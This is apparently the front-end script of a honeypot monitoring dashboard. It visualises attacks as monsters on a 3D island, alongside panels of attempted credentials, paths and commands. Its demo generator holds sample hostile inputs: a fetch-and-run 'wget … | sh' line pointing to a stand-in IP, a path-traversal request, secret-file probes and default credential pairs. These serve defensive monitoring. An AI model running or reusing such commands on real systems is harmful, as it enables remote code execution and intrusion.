/* Honey Watch dashboard: data, panels, and the link with the 3D world.
   It shows the signed-in account's attacks; without a session it sends to the sign-in page.
   Everything an attacker controls is written with textContent, never as HTML. */
import { createWorld } from './world.js';

const CATEGORIES = {
  'ssh-bruteforce': { name: 'Rôdeur', what: 'Brute-force SSH', model: 'walker', speed: 2.2, color: '#b9dba6' },
  'shell-intruder': { name: 'Infiltré', what: 'Shell obtenu, commandes tapées', model: 'infiltrator', speed: 2.4, color: '#c9a8ff' },
  'telnet-bruteforce': { name: 'Noyé', what: 'Brute-force Telnet (botnets IoT)', model: 'drowned', speed: 1.5, color: '#9fe9f2' },
  'ftp-bruteforce': { name: 'Porteur', what: 'Brute-force FTP', model: 'carrier', speed: 1.6, color: '#e2c08c' },
  'secret-hunter': { name: 'Rampant', what: 'Chasse aux secrets (.env, .git, backups)', model: 'crawler', speed: 3.2, color: '#ffd98a' },
  'cms-scan': { name: 'Fouineur', what: 'Scan WordPress, phpMyAdmin, admin', model: 'scavenger', speed: 3.4, color: '#c8e07a' },
  'exploit': { name: 'Enragé', what: 'Exploit (RCE, traversal, injection)', model: 'enraged', speed: 3.8, color: '#ff8478' },
  'web-crawler': { name: 'Traînard', what: 'Scan HTTP générique', model: 'straggler', speed: 1.2, color: '#c3d2d8' },
  'db-raid': { name: 'Colosse', what: 'Bases de données (MySQL, Redis, Mongo…)', model: 'brute', speed: 1.3, color: '#d9c9a8' },
  'remote-desktop': { name: 'Guetteur', what: 'Bureau à distance (RDP, VNC…)', model: 'watcher', speed: 2.0, color: '#ffc27a' },
  'iot-hijack': { name: 'Mécano', what: 'Objets connectés, caméras, VoIP, industriel', model: 'mechanic', speed: 1.9, color: '#ffa35c' },
  'port-probe': { name: 'Éclaireur', what: 'Sondage de ports, protocole non reconnu', model: 'scout', speed: 4.0, color: '#f0a3a3' },
};
const FALLBACK = CATEGORIES['port-probe'];
const MAX_LOG = 300;      // lines kept while watching live; scrolling down loads older ones without limit
const DEMO = new URLSearchParams(location.search).has('demo');
const HORDE = Number(new URLSearchParams(location.search).get('demo')) || 0;   // ?demo=200: about that many at once

const $ = (id) => document.getElementById(id);
const el = (tag, className, text) => {
  const node = document.createElement(tag);
  if (className) node.className = className;
  if (text !== undefined) node.textContent = text;
  return node;
};
const fmt = (n) => Number(n || 0).toLocaleString('fr-FR');
const flag = (code) => (/^[A-Z]{2}$/.test(code || '')
  ? String.fromCodePoint(...[...code].map((c) => 0x1f1a5 + c.charCodeAt(0))) + ' ' : '');
const clip = (s, n) => (s.length > n ? s.slice(0, n - 1) + '…' : s);

/* ---------- world ---------- */
let world = null;
try {
  world = createWorld($('world'), $('labels'));
  window.honeyWatch = world;                       // handy from the console: honeyWatch.count
} catch (err) {
  console.error(err);
}
$('nogl').hidden = Boolean(world);
const portraits = world ? world.portraits([...new Set(Object.values(CATEGORIES).map((c) => c.model))]) : {};

const pending = [];
function enqueue(ev) {
  pending.push(ev);
  if (pending.length > 1200) pending.splice(0, pending.length - 1200);   // burst: keep the newest
}
setInterval(() => {
  if (!world || !pending.length || document.hidden) return;
  for (let n = Math.ceil(pending.length / 6); n > 0; n--) {              // a burst lands faster than a trickle
    const ev = pending[0];
    const cat = CATEGORIES[ev.category] || FALLBACK;
    if (!world.spawn({ ...ev, label: clip(ev.summary || cat.name, 30) }, cat)) break;
    pending.shift();
  }
}, 160);

const tooltip = $('tooltip');
if (world) {
  world.onHover = (monster, x, y) => {
    tooltip.hidden = !monster;
    if (!monster) return;
    const { ev, cat } = monster;
    tooltip.textContent = `${cat.name} · ${cat.what}\n${flag(ev.country)}${ev.src_ip} → ${ev.service}:${ev.dst_port}\n${clip(ev.summary || '', 220)}`;
    tooltip.style.left = `${Math.min(x + 16, window.innerWidth - 360)}px`;
    tooltip.style.top = `${y + 16}px`;
  };
}

/* ---------- panels ---------- */
let stats = { total: 0, total_all: 0, unique_ips: 0, by_category: {}, top: {} };
let hours = 24;
let lootTab = 'combos';

const LOOT = [
  ['combos', 'Identifiants essayés'],
  ['passwords', 'Mots de passe'],
  ['usernames', 'Logins'],
  ['services', 'Protocoles'],
  ['ports', 'Ports visés'],
  ['paths', 'Chemins HTTP'],
  ['commands', 'Commandes'],
  ['downloads', 'Téléchargements'],
  ['scanners', 'Scanners'],
  ['clients', 'Clients'],
  ['user_agents', 'User-agents'],
  ['ips', 'IPs'],
  ['countries', 'Pays'],
];

function renderCounters() {
  $('c-total').textContent = fmt(stats.total);
  $('c-ips').textContent = fmt(stats.unique_ips);
  $('c-all').textContent = fmt(stats.total_all);
  $('empty').hidden = !world || stats.total_all > 0;
  $('empty').textContent = DEMO || stats.last_seen
    ? 'L’île est calme. Rien n’est encore sorti de la mer.'
    : 'Aucune sonde n’a encore rien envoyé. Installe la tienne depuis « Sondes ».';
}

function renderBestiary() {
  const list = $('bestiary');
  list.replaceChildren();
  const counts = stats.by_category || {};
  const max = Math.max(1, ...Object.values(counts));
  const order = Object.keys(CATEGORIES).sort((a, b) => (counts[b] || 0) - (counts[a] || 0));
  for (const key of order) {
    const cat = CATEGORIES[key];
    const count = counts[key] || 0;
    const li = el('li', count ? '' : 'none');
    li.style.setProperty('--share', `${Math.round((count / max) * 100)}%`);
    li.style.setProperty('--tint', cat.color);
    li.title = cat.what;
    const img = el('img');
    if (portraits[cat.model]) img.src = portraits[cat.model];
    img.alt = '';
    const label = el('div');
    label.append(el('div', 'name', cat.name), el('div', 'what', cat.what));
    li.append(img, label, el('div', 'count', fmt(count)));
    list.append(li);
  }
}

function lootRows(key) {
  const rows = (stats.top && stats.top[key]) || [];
  if (key === 'ips') return rows.map(([ip, country, count]) => [flag(country) + ip, count]);
  if (key === 'countries') return rows.map(([code, count]) => [flag(code) + code, count]);
  return rows;
}

function renderLoot() {
  const tabs = $('loot-tabs');
  tabs.replaceChildren();
  for (const [key, title] of LOOT) {
    if (key === 'countries' && !stats.geoip) continue;
    const button = el('button', key === lootTab ? 'on' : '', title);
    button.type = 'button';
    button.addEventListener('click', () => { lootTab = key; renderLoot(); });
    tabs.append(button);
  }
  const list = $('loot-list');
  list.replaceChildren();
  const rows = lootRows(lootTab);
  if (!rows.length) list.append(el('li', 'nothing', 'Rien pour l’instant.'));
  const max = Math.max(1, ...rows.map(([, count]) => count));
  for (const [value, count] of rows) {
    const li = el('li');
    li.style.setProperty('--share', `${Math.round((count / max) * 100)}%`);
    const label = el('span', 'value', String(value));
    label.title = String(value);
    li.append(label, el('span', 'count', fmt(count)));
    list.append(li);
  }
}

function addLog(ev, live = true) {
  const cat = CATEGORIES[ev.category] || FALLBACK;
  const li = el('li', live ? 'fresh' : '');
  const row = el('div', 'row');
  const img = el('img');
  if (portraits[cat.model]) img.src = portraits[cat.model];
  img.alt = cat.name;
  const body = el('div');
  const what = el('div', 'what', ev.summary || ev.kind);
  what.style.color = cat.color;
  body.append(what, el('div', 'meta', `${flag(ev.country)}${ev.src_ip} → ${ev.service}:${ev.dst_port}`));
  const when = new Date(ev.ts * 1000);
  const clock = when.toLocaleTimeString('fr-FR');
  const sameDay = when.toDateString() === new Date().toDateString();
  row.append(img, body, el('time', '', sameDay ? clock : `${when.toLocaleDateString('fr-FR', { day: '2-digit', month: '2-digit' })} ${clock}`));
  li.append(row);
  if (ev.id) li.dataset.id = ev.id;
  li.addEventListener('click', () => {
    const open = li.querySelector('pre');
    if (open) { open.remove(); return; }
    const { data, label, ...rest } = ev;
    li.append(el('pre', '', JSON.stringify({ ...rest, ...data }, null, 2)));
  });
  const list = $('log');
  const placeholder = list.querySelector('.nothing:not(.end)');
  if (placeholder) placeholder.remove();
  if (live) list.prepend(li); else list.append(li);
  // Only trim while the reader is at the top: whoever scrolled back in time keeps what they loaded.
  if (live && list.scrollTop < 40 && list.children.length > MAX_LOG) {
    while (list.children.length > MAX_LOG) list.lastChild.remove();
    historyEnd = false;
  }
}

/* Every read needs the session: once it is gone, back to the sign-in page. */
async function read(path) {
  const res = await fetch(path);
  if (res.status === 401) location.replace('/login.html');
  return res;
}

/* The journal goes back through the whole stored history: reaching the bottom loads the page before. */
let historyBusy = false, historyEnd = false;
async function loadOlder() {
  if (DEMO || historyBusy || historyEnd) return;
  const list = $('log');
  const oldest = list.lastElementChild && list.lastElementChild.dataset.id;
  historyBusy = true;
  try {
    const asked = hours;
    const res = await read(`/api/events?limit=100&hours=${hours}${oldest ? `&before_id=${oldest}` : ''}`);
    if (!res.ok) return;
    const { events } = await res.json();
    if (asked !== hours) return;                    // the period changed meanwhile: that page is no longer wanted
    events.forEach((ev) => addLog(ev, false));
    historyEnd = events.length < 100;
    if (historyEnd && list.children.length > 100) list.append(el('li', 'nothing end', hours ? 'Début de la période.' : 'Début de l’historique.'));
  } catch (err) { /* API down: the live badge already says so */ } finally {
    historyBusy = false;
  }
}
/* The journal shows the chosen period, like the counters: newest first, the rest on scroll. */
async function loadJournal(replay = false) {
  const asked = hours;
  try {
    const res = await read(`/api/events?limit=100&hours=${hours}`);
    if (!res.ok) return;
    const { events } = await res.json();
    if (asked !== hours) return;
    const list = $('log');
    list.replaceChildren();
    list.scrollTop = 0;
    if (!events.length) list.append(el('li', 'nothing', 'Aucune attaque sur cette période.'));
    events.forEach((ev) => addLog(ev, false));
    historyEnd = events.length < 100;
    if (replay) events.slice(0, 25).reverse().forEach(enqueue);   // replay the latest so the island is alive
  } catch (err) { /* API down: the live badge already says so */ }
}
$('log').addEventListener('scroll', (e) => {
  const list = e.currentTarget;
  if (list.scrollTop + list.clientHeight > list.scrollHeight - 300) loadOlder();
}, { passive: true });

function renderAll() {
  renderCounters();
  renderBestiary();
  renderLoot();
}

/* Live events can come by the hundred per second: the panels are redrawn once per frame at most,
   and the journal only writes the few newest lines of a burst. */
const fresh = [];
let dirty = false, lootDue = false, lootAt = 0;
function onLive(ev) {
  enqueue(ev);
  fresh.push(ev);
  if (fresh.length > 12) fresh.shift();
  stats.total += 1;
  stats.total_all += 1;
  stats.by_category[ev.category] = (stats.by_category[ev.category] || 0) + 1;
  dirty = true;
}
function flush(now) {
  requestAnimationFrame(flush);
  if (dirty) {
    dirty = false;
    for (const ev of fresh.splice(0, 3)) addLog(ev);
    if (fresh.length) dirty = true;
    renderCounters();
    renderBestiary();
  }
  if (lootDue && now - lootAt > 500) {
    lootDue = false;
    lootAt = now;
    renderLoot();
  }
}
requestAnimationFrame(flush);

/* ---------- data: the API, or a built-in generator with ?demo ---------- */
async function loadStats() {
  try {
    const res = await read(`/api/stats?hours=${hours}`);
    if (!res.ok) return;
    stats = await res.json();
    renderAll();
  } catch (err) { /* API down: the live badge already says so */ }
}

function connect() {
  const source = new EventSource('/api/stream');
  const badge = $('live');
  source.onopen = () => { badge.className = 'on'; badge.textContent = 'en direct'; };
  source.onerror = () => { badge.className = 'off'; badge.textContent = 'hors ligne'; };
  source.onmessage = (msg) => {
    try { onLive(JSON.parse(msg.data)); } catch (err) { /* malformed frame: skip it */ }
  };
}

function startDemo() {
  const pick = (list) => list[Math.floor(Math.random() * list.length)];
  const creds = [['root', '123456'], ['admin', 'admin'], ['root', 'toor'], ['pi', 'raspberry'], ['ubuntu', 'ubuntu'], ['oracle', 'oracle'], ['root', 'xc3511']];
  const login = (service, port, category) => () => {
    const [username, password] = pick(creds);
    return { service, dst_port: port, category, kind: `${service}.login`, username, password, summary: `${username} / ${password}`, top: { combos: `${username} / ${password}`, passwords: password, usernames: username } };
  };
  const http = (path, category) => () => ({ service: 'http', dst_port: 80, category, kind: 'http.request', summary: `GET ${path}`, top: { paths: path, user_agents: 'Mozilla/5.0 zgrab/0.x' } });
  const shell = (command) => () => ({ service: 'ssh', dst_port: 22, category: 'shell-intruder', kind: 'ssh.command', summary: `$ ${command}`, top: { commands: command } });
  const probe = (service, port, category) => () => ({ service, dst_port: port, category, kind: `${service}.session`, summary: `${service} :${port}`, top: {} });
  const scenarios = [
    login('ssh', 22, 'ssh-bruteforce'), login('ssh', 22, 'ssh-bruteforce'), login('ssh', 22, 'ssh-bruteforce'),
    login('telnet', 23, 'telnet-bruteforce'), login('ftp', 21, 'ftp-bruteforce'),
    http('/.env', 'secret-hunter'), http('/.git/config', 'secret-hunter'), http('/wp-login.php', 'cms-scan'),
    http('/phpmyadmin/', 'cms-scan'), http('/cgi-bin/../../bin/sh', 'exploit'), http('/', 'web-crawler'),
    shell('uname -a'), shell('wget http://203.0.113.9/x.sh -O- | sh'),
    probe('redis', 6379, 'db-raid'), probe('mongodb', 27017, 'db-raid'), probe('rdp', 3389, 'remote-desktop'),
    probe('rfb', 5900, 'remote-desktop'), probe('mqtt', 1883, 'iot-hijack'), probe('sip', 5060, 'iot-hijack'),
    probe('tcp', 8291, 'port-probe'), probe('tcp', 37215, 'port-probe'),
  ];
  const tops = {};
  const ips = new Set();
  const bump = (key, value) => {
    if (value === undefined || value === '') return;
    tops[key] = tops[key] || new Map();
    tops[key].set(value, (tops[key].get(value) || 0) + 1);
  };
  const ranked = (key) => [...(tops[key] || [])].sort((a, b) => b[1] - a[1]).slice(0, 12);

  $('demo-badge').hidden = false;
  $('account').textContent = 'Connexion';
  $('account').href = '/login.html';
  $('live').className = 'on';
  $('live').textContent = 'simulation';
  let id = 0;
  const emit = () => {
    const base = pick(scenarios)();
    const src_ip = `${pick(['198.51.100', '203.0.113', '192.0.2'])}.${1 + Math.floor(Math.random() * 60)}`;
    const { top, ...ev } = { ...base, id: ++id, ts: Date.now() / 1000, src_ip, sensor: 'demo', data: {} };
    Object.entries(top).forEach(([key, value]) => bump(key, value));
    bump('services', ev.service);
    bump('ports', ev.dst_port);
    bump('ips', src_ip);
    ips.add(src_ip);
    stats.unique_ips = ips.size;
    stats.top = Object.fromEntries(LOOT.map(([key]) => [key, ranked(key)]));
    stats.top.ips = ranked('ips').map(([ip, count]) => [ip, null, count]);
    onLive(ev);
    lootDue = true;
  };
  const loop = () => {
    if (!HORDE) { emit(); setTimeout(loop, 250 + Math.random() * 900); return; }
    for (let n = Math.max(1, Math.round(HORDE / 240)); n > 0; n--) emit();      // they last about 12 s each
    setTimeout(loop, 50);
  };
  for (let i = 0; i < 14; i++) setTimeout(emit, i * 120);
  setTimeout(loop, 2000);
}

/* ---------- start ---------- */
$('period').addEventListener('click', (e) => {
  const button = e.target.closest('button');
  if (!button) return;
  hours = Number(button.dataset.hours);
  $('period').querySelectorAll('button').forEach((b) => b.classList.toggle('on', b === button));
  if (!DEMO) { loadStats(); loadJournal(); }
});

// The island turns slowly by itself; the button (or the space bar) holds it still.
const rotateButton = $('rotate');
function setRotation(on) {
  if (world) world.autoRotate = on;
  rotateButton.setAttribute('aria-pressed', String(on));
  rotateButton.title = on ? 'Arrêter la rotation automatique' : 'Reprendre la rotation automatique';
  rotateButton.querySelector('span').textContent = on ? 'Rotation' : 'Vue fixe';
  try { localStorage.setItem('hw-rotate', on ? '1' : '0'); } catch (err) { /* private mode: not remembered */ }
}
let remembered = '1';
try { remembered = localStorage.getItem('hw-rotate') ?? '1'; } catch (err) { /* same */ }
setRotation(remembered !== '0');
rotateButton.addEventListener('click', () => setRotation(rotateButton.getAttribute('aria-pressed') !== 'true'));
window.addEventListener('keydown', (e) => {
  if (e.code === 'Space' && e.target === document.body) { e.preventDefault(); setRotation(rotateButton.getAttribute('aria-pressed') !== 'true'); }
});

// H hides the panels to enjoy the island alone (?clean starts that way).
const toggleClean = () => document.body.classList.toggle('clean');
if (new URLSearchParams(location.search).has('clean')) toggleClean();
window.addEventListener('keydown', (e) => {
  if (e.key.toLowerCase() === 'h' && !e.metaKey && !e.ctrlKey && !e.altKey) toggleClean();
});

renderAll();
$('log').append(el('li', 'nothing', 'En attente des premières attaques…'));

if (DEMO) {
  startDemo();
} else {
  (async () => {
    connect();                                      // live first: the counters may take a moment
    await Promise.all([loadStats(), loadJournal(true)]);
    setInterval(loadStats, 20000);
  })();
}
